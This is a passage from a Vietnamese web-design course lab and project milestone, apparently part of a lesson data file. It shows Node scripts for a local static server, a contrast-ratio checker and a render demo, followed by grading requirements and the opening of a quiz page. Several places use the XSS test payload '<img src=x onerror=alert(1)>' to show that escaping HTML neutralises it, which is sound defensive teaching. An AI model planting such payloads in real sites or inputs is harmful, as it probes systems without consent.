node 07-render-demo.mjs
node 06-tuong-phan.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// 04-serve.mjs — máy chủ tĩnh tí hon, KHÔNG cần cài gói. module và fetch không chạy khi bấm đúp mở tệp (file://),</span>
<span class="tok-comment">// nên phải phục vụ qua http://.</span>
<span class="tok-comment">// Chạy:  node 04-serve.mjs 02-loi-giai 18730     (thư mục site, cổng) — dừng bằng Ctrl+C</span>
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

const KIEU = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8', '.svg': 'image/svg+xml', '.txt': 'text/plain; charset=utf-8', '.xml': 'application/xml; charset=utf-8' };

export function batDau(thuMuc, cong) {
  const goc = path.resolve(thuMuc);
  const may = http.createServer((req, res) =&gt; {
    const duong = decodeURIComponent(new URL(req.url, 'http://localhost').pathname);
    const tep = path.normalize(path.join(goc, duong === '/' ? '/index.html' : duong));
    const hopLe = tep.startsWith(goc + path.sep) &amp;&amp; fs.existsSync(tep) &amp;&amp; fs.statSync(tep).isFile();
    if (!hopLe) { res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' }); res.end('Không có tệp này'); return; }
    res.writeHead(200, { 'Content-Type': KIEU[path.extname(tep)] ?? 'application/octet-stream' });
    fs.createReadStream(tep).pipe(res);
  });
  return new Promise((xong) =&gt; may.listen(cong, '127.0.0.1', () =&gt; xong(may)));
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const cong = Number(process.argv[3] ?? 18730);
  await batDau(process.argv[2] ?? '.', cong);
  console.log(&#96;Mở trình duyệt: http://127.0.0.1:&#36;{cong}/   (Ctrl+C để dừng)&#96;);
}</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// 05-thu-may-chu.mjs — bật máy chủ ở cổng 18731, "đóng vai trình duyệt" xin vài đường dẫn, in mã trạng thái và Content-Type, rồi tắt.</span>
import { batDau } from './04-serve.mjs';

const may = await batDau('02-loi-giai', 18731);
for (const duong of ['/', '/js/main.js', '/data/sach.json', '/css/style.css', '/robots.txt', '/data/khong-co.json']) {
  const r = await fetch('http://127.0.0.1:18731' + duong);
  console.log(String(r.status), duong.padEnd(22), r.headers.get('content-type'));
}
const r = await fetch('http://127.0.0.1:18731/data/sach.json');
const sach = await r.json();
console.log('fetch + .json() cho', sach.length, 'quyển; quyển đầu:', sach[0].ten);
may.close();</code></pre>
<div class="out">200 /                      text/html; charset=utf-8
200 /js/main.js            text/javascript; charset=utf-8
200 /data/sach.json        application/json; charset=utf-8
200 /css/style.css         text/css; charset=utf-8
200 /robots.txt            text/plain; charset=utf-8
404 /data/khong-co.json    text/plain; charset=utf-8
fetch + .json() cho 3 quyển; quyển đầu: Nhập môn lập trình web</div>
<p>Hai dòng đáng chú ý: <code>/js/main.js</code> được trả với kiểu <code>text/javascript</code> (trình duyệt đòi đúng kiểu này mới nạp module), và đường dẫn không có thì trả <code>404</code> — đúng là cái mà <code>res.ok</code> trong <code>main.js</code> sẽ bắt.</p>
<pre><code class="language-javascript"><span class="tok-comment">// 07-render-demo.mjs — cùng một dòng dữ liệu "độc", hai cách vẽ: nối chuỗi (khởi đầu) và renderSach có thoát HTML (lời giải).</span>
import fs from 'node:fs';
import { renderDanhSach } from './02-loi-giai/js/sach-card.js';

const sach = JSON.parse(fs.readFileSync('02-loi-giai/data/sach.json', 'utf8'));
const doc = sach[2];
console.log('dữ liệu độc  :', doc.ten);
console.log('nối chuỗi    : &lt;li&gt;' + doc.ten + ' — ' + doc.gia + 'đ — ' + doc.nguoiBan + '&lt;/li&gt;');
console.log('có thoát HTML:', renderDanhSach([doc]));
console.log('--- cả danh sách ---');
for (const dong of renderDanhSach(sach).split('&lt;/li&gt;').filter(Boolean)) console.log(dong + '&lt;/li&gt;');</code></pre>
<div class="out">dữ liệu độc  : &lt;img src=x onerror=alert(1)&gt;
nối chuỗi    : &lt;li&gt;&lt;img src=x onerror=alert(1)&gt; — 1000đ — Kẻ lạ&lt;/li&gt;
có thoát HTML: &lt;li class="the"&gt;&lt;h3&gt;&amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/h3&gt;&lt;p&gt;1.000 ₫ · người bán: Kẻ lạ&lt;/p&gt;&lt;/li&gt;
--- cả danh sách ---
&lt;li class="the"&gt;&lt;h3&gt;Nhập môn lập trình web&lt;/h3&gt;&lt;p&gt;45.000 ₫ · người bán: Minh&lt;/p&gt;&lt;/li&gt;
&lt;li class="the"&gt;&lt;h3&gt;Cấu trúc dữ liệu &amp;amp; giải thuật&lt;/h3&gt;&lt;p&gt;60.000 ₫ · người bán: Lan&lt;/p&gt;&lt;/li&gt;
&lt;li class="the"&gt;&lt;h3&gt;&amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/h3&gt;&lt;p&gt;1.000 ₫ · người bán: Kẻ lạ&lt;/p&gt;&lt;/li&gt;</div>
<p>Dòng "nối chuỗi" là cách bản khởi đầu làm: thẻ <code>&lt;img onerror&gt;</code> còn nguyên và sẽ chạy. Dòng "có thoát HTML": <code>&lt;</code> thành <code>&amp;lt;</code>, nên trình duyệt hiện đúng chữ <code>&lt;img src=x…&gt;</code> như một cái tên kỳ quặc, không chạy gì cả. Cuối cùng là tỉ lệ tương phản:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 06-tuong-phan.mjs — in tỉ lệ tương phản của các cặp màu: bản KHỞI ĐẦU (cứng trong CSS) và bản LỜI GIẢI (biến CSS).</span>
import { tuongPhan } from './lib.mjs';

const cap = [
  ['khởi đầu: chữ #888888 trên nền #ffffff', '#888888', '#ffffff'],
  ['khởi đầu: link #6b9bff trên nền #ffffff', '#6b9bff', '#ffffff'],
  ['khởi đầu: chữ #aac4f5 trên thanh #3b6fd8', '#aac4f5', '#3b6fd8'],
  ['sáng: --chu #1f2937 trên --nen #ffffff', '#1f2937', '#ffffff'],
  ['sáng: --link #1d4ed8 trên --nen #ffffff', '#1d4ed8', '#ffffff'],
  ['sáng: --chu-nhan #ffffff trên --nhan #1d4ed8', '#ffffff', '#1d4ed8'],
  ['tối: --chu #e5e7eb trên --nen #111827', '#e5e7eb', '#111827'],
  ['tối: --link #93c5fd trên --nen #111827', '#93c5fd', '#111827'],
  ['tối: --chu-nhan #ffffff trên --nhan #1e3a8a', '#ffffff', '#1e3a8a'],
];
for (const [ten, a, b] of cap) {
  const t = tuongPhan(a, b);
  console.log(ten.padEnd(48), t.toFixed(2).padStart(5) + ':1', t &gt;= 4.5 ? 'ĐẠT' : 'TRƯỢT');
}</code></pre>
<div class="out">khởi đầu: chữ #888888 trên nền #ffffff            3.54:1 TRƯỢT
khởi đầu: link #6b9bff trên nền #ffffff           2.71:1 TRƯỢT
khởi đầu: chữ #aac4f5 trên thanh #3b6fd8          2.68:1 TRƯỢT
sáng: --chu #1f2937 trên --nen #ffffff           14.68:1 ĐẠT
sáng: --link #1d4ed8 trên --nen #ffffff           6.70:1 ĐẠT
sáng: --chu-nhan #ffffff trên --nhan #1d4ed8      6.70:1 ĐẠT
tối: --chu #e5e7eb trên --nen #111827            14.33:1 ĐẠT
tối: --link #93c5fd trên --nen #111827            9.84:1 ĐẠT
tối: --chu-nhan #ffffff trên --nhan #1e3a8a      10.36:1 ĐẠT</div>
<p>Ba dòng "khởi đầu" đều dưới 4,5:1 — đúng lý do người dùng than "chữ xám nhìn không rõ". Sau cùng, mở lời giải trong trình duyệt và tự xác nhận: chạy <code>node 04-serve.mjs 02-loi-giai 18730</code>, mở <code>http://127.0.0.1:18730/</code>. Bạn sẽ thấy ba quyển sách, quyển thứ ba hiện nguyên chữ <code>&lt;img src=x onerror=alert(1)&gt;</code> làm tiêu đề và KHÔNG có hộp thoại; tab Console sạch lỗi; tab Network có <code>main.js</code>, <code>sach-card.js</code>, <code>format.js</code> và <code>sach.json</code>. Đổi hệ điều hành sang chế độ tối thì nền trang đổi theo ngay.</p>

<h3>🚀 Thử thách thêm (cho người muốn đi xa)</h3>
<ul>
<li>Viết <code>sach-card.test.mjs</code> dùng <code>node:test</code> và <code>node:assert</code> (có sẵn trong Node, không cần cài gói) kiểm <code>escapeHtml</code> với năm ký tự đặc biệt; chạy bằng <code>node --test</code>.</li>
<li>Thêm nút đổi chế độ sáng/tối bằng tay (lưu lựa chọn vào <code>localStorage</code>) và kiểm lại B3 cho cả hai chế độ.</li>
<li>Dùng container query (bài A.3) để thẻ sách tự đổi từ một cột sang hai cột theo bề rộng của <em>khung chứa</em>, không theo bề rộng cửa sổ.</li>
<li>Chạy Lighthouse (bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-5-thu-nghiem-kiem-tra">4.5</a>) trên bản khởi đầu và bản lời giải khi phục vụ qua máy chủ; so sánh từng mục báo lỗi. Điểm số máy bạn khác máy người khác — hãy nhìn chiều thay đổi và từng mục cụ thể, đừng đuổi theo một con số.</li>
<li>Đưa lời giải lên GitHub Pages (bài <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">1.8</a>), đổi <code>sach.example</code> thành địa chỉ thật, làm ảnh chia sẻ dạng PNG/JPG thật cho <code>og:image</code> (thường dùng PNG hoặc JPG chứ không dùng SVG), rồi dán link vào Zalo/Facebook xem thẻ xem trước.</li>
</ul>

<h3>🛠 Mốc dự án — nâng cấp dự án xuyên suốt của bạn</h3>
<p>Đến đây dự án bạn đã chọn ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d0-4-bat-dau-tai-day">bài 0.4</a> là một website nhiều trang, responsive, có JavaScript. Mốc này nâng nó từ "chạy được" lên "đáng tin": bạn áp đúng 4 nhóm của lab lên CHÍNH dự án của mình. Mốc áp cho đề tài bạn đã đăng ký; đề tài tự chọn làm theo yêu cầu chung, yêu cầu nào không hợp thì ghi trong README phần nào của đề tài luyện kỹ năng đó thay thế.</p>
<p>Bộ chấm viết cho site mẫu, nên với dự án của bạn hãy làm một <strong>bản sao</strong> tên <code>03-kiem-du-an.mjs</code> và giữ nguyên bản gốc. Đặt bản sao cạnh <code>lib.mjs</code> (nó <code>import</code> tệp này). Trong thư mục dự án thêm <code>package.json</code> có <code>{ "type": "module" }</code>.</p>
<div class="callout warn"><p><strong>Đối số là THƯ MỤC, không phải tên tệp:</strong> <code>node 03-kiem-du-an.mjs duong-dan-du-an</code>. Nhóm A–C đọc cố định <code>index.html</code>, <code>css/style.css</code>, <code>robots.txt</code>, <code>sitemap.xml</code> trong thư mục đó (nhóm D đọc thêm <code>js/</code> và <code>data/</code>). Muốn chấm trang khác, sửa <code>doc('index.html')</code> trong bản sao (hoặc chép trang đó thành <code>index.html</code> trong một bản sao thư mục).</p></div>
<p>Nhóm A–C cũng không tự khớp với mọi dự án. Ba điều kiện hay làm bạn bị LỖI:</p>
<ul>
<li><strong>A1</strong> báo LỖI nếu trang không có thẻ <code>&lt;script src&gt;</code> nào, kể cả khi trang đó không cần JavaScript.</li>
<li><strong>B1</strong> đòi ít nhất 6 lần dùng <code>var(--</code> trong <code>css/style.css</code> (và không còn hex ngoài chỗ khai biến).</li>
<li><strong>B3</strong> đòi đúng tên biến <code>--chu</code>, <code>--nen</code>, <code>--link</code>, <code>--chu-nhan</code>, <code>--nhan</code>, giá trị viết bằng hex 6 số (<code>#1f2937</code>, không phải <code>#fff</code> hay <code>rgb()</code>).</li>
</ul>
<p>Điều kiện nào không hợp dự án thì được ghi là <strong>ngoại lệ trong README</strong>: mã phép kiểm, lý do, và bạn đã tự kiểm bằng cách nào.</p>
<p><strong>Nhóm D</strong> phải sửa nhiều hơn là đổi tên tệp và tên hàm. D2 còn đòi mỗi phần tử có <code>ten</code>, <code>gia</code> (số), <code>nguoiBan</code>; D3 gọi hàm vẽ với đúng ba trường đó và đòi hàm <code>dinhDangGia</code>. Portfolio hay trang CLB không có giá sẽ luôn LỖI nếu bạn không sửa: điều kiện <code>okDuLieu</code>, đối tượng thử trong D3, và bỏ phép kiểm giá. Ví dụ cho portfolio (dữ liệu có <code>ten</code>, <code>moTa</code>; đổi cả <code>data/sach.json</code> thành <code>data/du-an.json</code>):</p>
<pre><code class="language-javascript">// D2 — okDuLieu
const okDuLieu = Array.isArray(mang) &amp;&amp; mang.length &gt; 0 &amp;&amp; mang.every((s) =&gt; typeof s.ten === 'string' &amp;&amp; typeof s.moTa === 'string');

// D3 — bên trong khối try: không còn dinhDangGia vì đề tài không có giá
const { renderDuAn } = await import(pathToFileURL(path.join(goc, 'js/the-du-an.js')).href);
const kq = renderDuAn({ ten: '&lt;img src=x onerror=alert(1)&gt;', moTa: 'A' });
okD3 = !kq.includes('&lt;img') &amp;&amp; kq.includes('&amp;lt;img');
chiTietD3 = &#96;tên độc được thoát: &#36;{okD3}&#96;;</code></pre>
<p>Giữ <code>js/format.js</code> để <code>the-du-an.js</code> import <code>escapeHtml</code>; <code>main.js</code> vẫn giữ tên này.</p>
<h3>✅ Yêu cầu bắt buộc</h3>
<ol>
<li><strong>Đo trước:</strong> chạy bộ chấm (bản sao) lên dự án, lưu nguyên output vào <code>docs/truoc.txt</code>; chạy Lighthouse (Chrome DevTools → tab Lighthouse) và chụp ảnh kết quả.</li>
<li><strong>Nhóm A:</strong> mọi trang: script <code>defer</code> hoặc module; mọi ảnh có <code>width</code>/<code>height</code>; ảnh đầu trang không lazy; animation (nếu có) chỉ dùng <code>transform</code>/<code>opacity</code>.</li>
<li><strong>Nhóm B:</strong> màu chính của dự án thành biến CSS; có chế độ tối; mọi cặp chữ/nền ≥ 4,5:1 (đo bằng <code>tuongPhan</code>).</li>
<li><strong>Nhóm C:</strong> mỗi trang có <code>title</code> và <code>description</code> RIÊNG, một <code>h1</code>, canonical, thẻ Open Graph; có <code>robots.txt</code> và <code>sitemap.xml</code> liệt kê mọi trang.</li>
<li><strong>Nhóm D:</strong> chuyển ít nhất MỘT danh sách của đề tài (xem bảng) ra JSON, lấy bằng fetch (đủ 4 trạng thái), vẽ bằng một hàm "thành phần" có thoát HTML.</li>
<li><strong>Nhật ký:</strong> <code>docs/nang-cap.md</code> có bảng trước/sau cho từng nhóm (điểm bộ chấm, ảnh Console, ghi chú Lighthouse) và một đoạn "điều làm mình bất ngờ".</li>
<li><strong>Git:</strong> ít nhất 4 commit (mỗi nhóm một), kèm <code>docs/sau.txt</code> là output bộ chấm sau khi sửa.</li>
</ol>
<h3>⭐ Nâng cao (tuỳ chọn)</h3>
<ul><li>Viết test <code>node:test</code> cho hàm thành phần của dự án.</li><li>Triển khai bản nâng cấp lên GitHub Pages và kiểm thẻ xem trước khi chia sẻ link.</li></ul>
<h3>🧭 Mốc này nghĩa là gì với từng đề tài</h3>
<table><thead><tr><th>Đề tài</th><th>Phần bạn làm ở mốc này</th></tr></thead><tbody>
<tr><td>Portfolio cá nhân</td><td>Danh sách dự án đã làm ra <code>du-an.json</code> và vẽ bằng fetch; mỗi trang dự án có title/OG riêng để link chia sẻ ra thẻ đẹp khi nộp CV</td></tr>
<tr><td>Trang CLB trường</td><td>Danh sách sự kiện/thành viên ra JSON; chế độ tối cho người xem buổi tối; sitemap cho trang sự kiện</td></tr>
<tr><td>Quán cà phê</td><td>Thực đơn ra <code>thuc-don.json</code>, giá định dạng "45.000 ₫"; ảnh món có kích thước (không nhảy bố cục khi mạng yếu); title có tên quán + khu vực</td></tr>
<tr><td>Landing page sản phẩm</td><td>Ảnh hero là ảnh LCP: có kích thước, không lazy; thẻ Open Graph chuẩn vì link sẽ được chia sẻ nhiều; tương phản nút kêu gọi hành động ≥ 4,5:1</td></tr>
<tr><td>Blog du lịch</td><td>Danh sách bài viết ra JSON; mỗi bài một title/description riêng, canonical, sitemap; ảnh nhiều nên A3 là trọng tâm</td></tr>
<tr><td>Đề tài tự chọn</td><td>Chọn MỘT danh sách dữ liệu của đề tài làm phần D; các nhóm A–C áp cho mọi trang</td></tr>
</tbody></table>
<div class="callout ok"><p><strong>🎯 Đạt khi</strong></p><ul><li>Output <code>docs/sau.txt</code> cho điểm cao hơn rõ rệt so với <code>docs/truoc.txt</code> và mọi nhóm A–C của dự án ĐẠT (phép nào là ngoại lệ thì README ghi rõ mã, lý do và cách bạn tự kiểm)</li><li>Console của trang chính sạch lỗi khi phục vụ qua <code>http://</code>; tên sách/món "độc" như <code>&lt;img src=x onerror=alert(1)&gt;</code> hiện thành chữ, không chạy</li><li>Nhật ký có đủ bốn nhóm và Git có ≥ 4 commit tương ứng</li></ul></div>
<h3>📤 Nộp bài</h3>
<ul><li>link repo + commit/tag của mốc này</li><li>ảnh chụp: output bộ chấm trước và sau, Console trước và sau</li></ul>
<p>Dán link repo (và commit hoặc tag hoàn thành mốc này) vào khung nộp bài bên dưới bài này, tick các mục "Đạt khi", rồi đánh dấu mốc đã xong. Làm xong, bạn có thể thử sức với <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-7-quiz">bài kiểm tra phần nâng cao (A.7)</a>.</p>
<p class="note-ct">Muốn đi tiếp sau môn này: môn <a href="/academy/courses/front-end-web-development-with-react">FER202 — Front-End Web Development with React</a> và khoá <a href="/courses/react/learn?lessonSlug=rx-1-3-danh-sach">React — hiển thị danh sách và key</a> biến "hàm vẽ một quyển sách" của bạn thành component thật. Muốn hiểu sâu hơn phần hiệu năng ở nhóm A: khoá web-foundations bài <a href="/courses/web-foundations/learn?lessonSlug=wf-15-1-rendering-pipeline">15.1 — Trình duyệt vẽ một trang thế nào</a> và <a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">14.4 — Đo hiệu năng</a>; phần module/fetch nền ở <a href="/courses/web-foundations/learn?lessonSlug=wf-5-5-es-modules">5.5 — ES module</a> và <a href="/courses/web-foundations/learn?lessonSlug=wf-5-4-fetch-apis">5.4 — fetch</a>; biến màu và chế độ tối ở <a href="/courses/web-foundations/learn?lessonSlug=wf-12-4-tokens-theming">12.4 — Token thiết kế và chế độ sáng/tối</a>.</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>Vì sao <code>defer</code> sửa được lỗi <code>null</code>?</strong> Script thường ở <code>&lt;head&gt;</code> chạy ngay, khi thẻ cần tìm chưa được đọc tới. Với <code>defer</code>, tệp script ngoài được tải song song và chỉ chạy sau khi đọc xong HTML, lúc phần tử đã có.</li>
<li><strong><code>fetch</code> gặp 404 có reject không?</strong> Không. Promise vẫn thành công và trả về <code>Response</code>; nó reject khi không nhận được phản hồi dùng được (mất mạng, bị CORS chặn…). Phải tự kiểm <code>res.ok</code>.</li>
<li><strong>Chặn XSS bằng cách nào?</strong> Coi dữ liệu là chữ: thoát ký tự HTML trước khi ghép vào <code>innerHTML</code>, hoặc tạo phần tử rồi gán <code>textContent</code>.</li>
</ul>

<h3>🎯 Đề thi hay hỏi</h3>
<div class="callout warn"><p>Lab này <strong>vượt giáo trình</strong>. Dưới đây chỉ ôn các ý nền của Chương 1–5 mà đề có thể chạm tới, không phải dự đoán đề.</p></div>
<ul>
<li><strong>Script đặt ở <code>&lt;head&gt;</code> không thấy phần tử, sửa sao?</strong> Thêm <code>defer</code>, hoặc đặt script cuối <code>&lt;body&gt;</code>.</li>
<li><strong><code>alt</code> để làm gì?</strong> Chữ thay thế cho trình đọc màn hình và khi ảnh không tải được. Ảnh chỉ để trang trí thì <code>alt=""</code>.</li>
<li><strong>Một trang nên có mấy <code>h1</code>?</strong> Nên đúng một, nêu chủ đề chính. Đây là quy ước tốt, không phải lỗi cú pháp nếu có hai.</li>
<li><strong><code>index.html</code> nằm cạnh thư mục <code>img/</code>, viết đường dẫn ảnh và kích thước thế nào?</strong> <code>&lt;img src="img/banner.svg" width="1200" height="400" alt="…"&gt;</code>: đường dẫn tương đối; <code>width</code>/<code>height</code> là số, không có "px", giúp trình duyệt giữ chỗ.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Tạo thư mục <code>lab-nang-cao</code>; chép <code>lib.mjs</code>, <code>03-kiem.mjs</code> và site khởi đầu (<code>01-khoi-dau</code>, bốn tệp).</li>
<li>Chạy <code>node 03-kiem.mjs 01-khoi-dau</code> và ghi lại điểm (phải là 0/12). Mở trang trong Chrome, mở Console, tìm dòng <code>TypeError</code>.</li>
<li>Chỉ làm NHÓM A: thêm <code>defer</code>, đổi <code>left</code> thành <code>transform</code> trong <code>@keyframes</code>, thêm width/height cho banner và gỡ <code>lazy</code>.</li>
<li>Chạy lại bộ chấm và so với kết quả dưới đây.</li>
</ol>
<p><strong>Đạt khi:</strong> ba dòng A1, A2, A3 đều <code>ĐẠT</code> và dòng cuối là <code>Điểm: 3/12</code> (các nhóm khác chưa làm nên vẫn LỖI — thế là đúng).</p></div>
<div class="out">== Nhóm A — đường render (bài A.2)
ĐẠT A1 mọi &lt;script src&gt; có defer hoặc type="module" — 0/1 script chặn parser
ĐẠT A2 @keyframes không đổi thuộc tính gây layout (left/top/width/height/margin)
ĐẠT A3 mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy — 0/1 ảnh thiếu kích thước; ảnh đầu lazy: không
…
Điểm: 3/12</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Lab (bài thực hành lớn)</span><span class="v">bài bạn tự làm từ đề tới nộp, có rubric chấm; khác bài đọc là phải gõ và chạy.</span></div>
<div class="kv"><span class="k">Linter (bộ soát lỗi mã)</span><span class="v">chương trình đọc mã và báo chỗ vi phạm quy tắc; bộ chấm 03-kiem.mjs là một linter nhỏ.</span></div>
<div class="kv"><span class="k">defer / module (hoãn chạy script)</span><span class="v">cách nạp script mà không chặn trình duyệt đọc HTML; chạy sau khi trang đã đọc xong.</span></div>
<div class="kv"><span class="k">CLS (Cumulative Layout Shift — độ xê dịch bố cục)</span><span class="v">đo việc nội dung nhảy chỗ khi tải; ảnh có width/height giúp giảm.</span></div>
<div class="kv"><span class="k">Contrast ratio (tỉ lệ tương phản)</span><span class="v">số đo độ khác nhau giữa chữ và nền; WCAG AA yêu cầu ≥ 4,5:1 cho chữ thường.</span></div>
<div class="kv"><span class="k">Canonical (địa chỉ chính thức)</span><span class="v">thẻ link báo cho công cụ tìm kiếm URL "gốc" của trang khi có nhiều địa chỉ trỏ tới cùng nội dung.</span></div>
<div class="kv"><span class="k">Escape (thoát ký tự)</span><span class="v">đổi ký tự đặc biệt của HTML thành thực thể (&lt; thành &amp;lt;) để dữ liệu luôn là chữ.</span></div>
<div class="kv"><span class="k">Ticket / commit / PR</span><span class="v">phiếu báo lỗi / một lần ghi thay đổi trong Git / đề nghị gộp mã để người khác soát.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Nhận mã cũ thì ĐO trước (bộ chấm, Console, DevTools), sửa MỘT nhóm, đo lại — không đoán, không sửa hết một lượt.</li>
<li>Nhóm A: script có <code>defer</code>/module, animation bằng <code>transform</code>, ảnh có width/height và ảnh đầu trang không lazy.</li>
<li>Nhóm B: màu theo vai trò qua biến CSS, chế độ tối bằng <code>prefers-color-scheme</code>, tương phản chữ ≥ 4,5:1 tính bằng công thức.</li>
<li>Nhóm C: title/description cụ thể, một h1, liên kết và alt có nghĩa, canonical + Open Graph + robots.txt + sitemap.xml.</li>
<li>Nhóm D: module + JSON + fetch (kiểm <code>res.ok</code>), và mọi chữ từ dữ liệu phải được thoát trước khi vào HTML để chặn XSS.</li>
<li>Bộ chấm xanh chưa phải đích: người đọc thật và Lighthouse mới là thước cuối; rồi bạn áp cùng quy trình lên dự án của mình.</li>
</ul>

<h3>📚 Nguồn học thêm</h3>
<a class="link-card" href="https://web.dev/articles/vitals" target="_blank" rel="noopener"><span class="lc-ico">⚡</span><span class="lc-body"><span class="lc-title">web.dev — Core Web Vitals</span><span class="lc-sub">Giải thích LCP, INP, CLS và cách đo; nền cho nhóm A.</span></span></a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules" target="_blank" rel="noopener"><span class="lc-ico">📜</span><span class="lc-body"><span class="lc-title">MDN — JavaScript modules</span><span class="lc-sub">import/export, type="module" và các lỗi hay gặp; nền cho nhóm D.</span></span></a>
<a class="link-card" href="https://developers.google.com/search/docs/fundamentals/seo-starter-guide" target="_blank" rel="noopener"><span class="lc-ico">🔎</span><span class="lc-body"><span class="lc-title">Google — SEO Starter Guide</span><span class="lc-sub">Hướng dẫn chính thức về title, description, URL và nội dung; nền cho nhóm C.</span></span></a>
<a class="link-card" href="https://developer.chrome.com/docs/lighthouse/overview" target="_blank" rel="noopener"><span class="lc-ico">🏮</span><span class="lc-body"><span class="lc-title">Chrome — Lighthouse overview</span><span class="lc-sub">Cách chạy Lighthouse để đo trước/sau cho nhật ký và Mốc dự án.</span></span></a>
</div>
`,
    },
    {
      title: "A.7 — Advanced section quiz|||A.7 — Kiểm tra phần nâng cao",
      slug: "wed201c-d7-7-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống ôn chương 7 (render, CSS hiện đại, SEO và Core Web Vitals, ES module và fetch), có mã Node và đo Chrome để tự kiểm đáp án.",
      content: `
<div class="ml-en">
<span class="eyebrow">WED201c · Advanced · Lesson A.7 · Quiz · review of lessons A.2–A.5</span>
<h2>Advanced quiz: eight questions to see whether browser painting, modern CSS, SEO and fetch have stuck</h2>
<p class="lead">Eight scenario questions covering the four teaching lessons of chapter 7 (A.2 to A.5), two per lesson and in lesson order. Answer from memory first. Then check yourself in two ways: run a Node file that computes the answers, and let a real Chrome measure each page so the browser itself answers you.</p>
<p>The questions live in the quiz part of the system; this page is the "preparation room" and the "answer-checking room". Chapter 7 is the advanced part and goes <strong>beyond the WED201c syllabus</strong> (it matches no MOOC or FLM session), so the school TE rarely asks it directly; but it is the base for your SWP391 project, for OJT interviews and for FER202 later. This lesson teaches nothing new: every question only uses what lessons A.2–A.5 taught. Lesson A.6 is the lab and project milestone; you can do it before or after this quiz.</p>
<h3>Self-check before you start</h3>
<p>If you can nod to all six lines, go ahead. For any line you are unsure about, reopen the matching lesson for about ten minutes.</p>
<ul>
<li>I can tell <code>display: none</code>, <code>visibility: hidden</code> and <code>opacity: 0</code> apart by space, clicks and Tab (lesson A.2).</li>
<li>I know a plain script in <code>&lt;head&gt;</code> blocks the parser, and <code>defer</code> only works when there is a <code>src</code> (lesson A.2).</li>
<li>I know a CSS variable that points to another variable is resolved where it is declared, and that <code>@media</code> measures the window while <code>@container</code> measures the container (lesson A.3).</li>
<li>I can say that <code>robots.txt</code> is a public request, not a lock (lesson A.4).</li>
<li>I know an image without <code>width</code>/<code>height</code> causes CLS (Cumulative Layout Shift) and how to fix it (lesson A.4).</li>
<li>I know a module page must be opened through <code>http://</code>, and that <code>fetch</code> does not throw on a 404 (lesson A.5).</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — the most-missed question: question 3 (a variable that points to a variable).</strong> Many people read <code>--btn-bg: var(--brand)</code> as "always equal to the current --brand". Wrong: the variable is resolved where it is declared (<code>:root</code>), so when you change <code>--brand</code> in a child block, <code>--btn-bg</code> has already locked the old colour. Measured in Chrome: inside <code>.theme-red</code> the variable <code>--brand</code> reads <code>#c62828</code> but the button background is still <code>rgb(11, 87, 208)</code>. How to avoid it: redeclare the dependent variable in the same block where you change the base variable.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — the question that surprises people: question 1 (<code>opacity: 0</code> is not "fully hidden").</strong> An element faded to 0 still takes space, still takes clicks and can still be reached with Tab. How to avoid it: to hide and keep the space use <code>visibility: hidden</code>; to hide and drop the space use <code>display: none</code>; to really stop a user, check permissions on the server.</p></div>
<h3>Chapter 7 in one picture</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Lesson A.2</span><span class="lz-t">How the browser paints</span><span class="lz-d">Hiding with CSS, defer → questions 1, 2</span></div><div class="lz-step"><span class="lz-k">Lesson A.3</span><span class="lz-t">Modern CSS</span><span class="lz-d">CSS variables, container queries → questions 3, 4</span></div><div class="lz-step"><span class="lz-k">Lesson A.4</span><span class="lz-t">SEO and performance</span><span class="lz-d">robots.txt, CLS → questions 5, 6</span></div><div class="lz-step"><span class="lz-k">Lesson A.5</span><span class="lz-t">Towards React</span><span class="lz-d">ES modules, fetch → questions 7, 8</span></div></div>
<h3>When a question is wrong, where to go back</h3>
<table><thead><tr><th>Question</th><th>Topic</th><th>Reopen</th><th>Sign that you remember it wrongly</th></tr></thead><tbody><tr><td>1</td><td>Hide: display / visibility / opacity</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">Lesson A.2</a></td><td>You think opacity:0 means "gone"</td></tr><tr><td>2</td><td>defer and script order</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">Lesson A.2</a></td><td>You think async or an inline defer fixes it</td></tr><tr><td>3</td><td>Variable that points to a variable</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-3-css-hien-dai">Lesson A.3</a></td><td>You expect the dependent variable to follow the new value</td></tr><tr><td>4</td><td>@media vs @container</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-3-css-hien-dai">Lesson A.3</a></td><td>You think @media knows where the card sits</td></tr><tr><td>5</td><td>robots.txt is not security</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">Lesson A.4</a></td><td>You think Disallow locks the page</td></tr><tr><td>6</td><td>CLS and width/height</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">Lesson A.4</a></td><td>You think lazy loading reserves space</td></tr><tr><td>7</td><td>Modules need http://</td><td><a 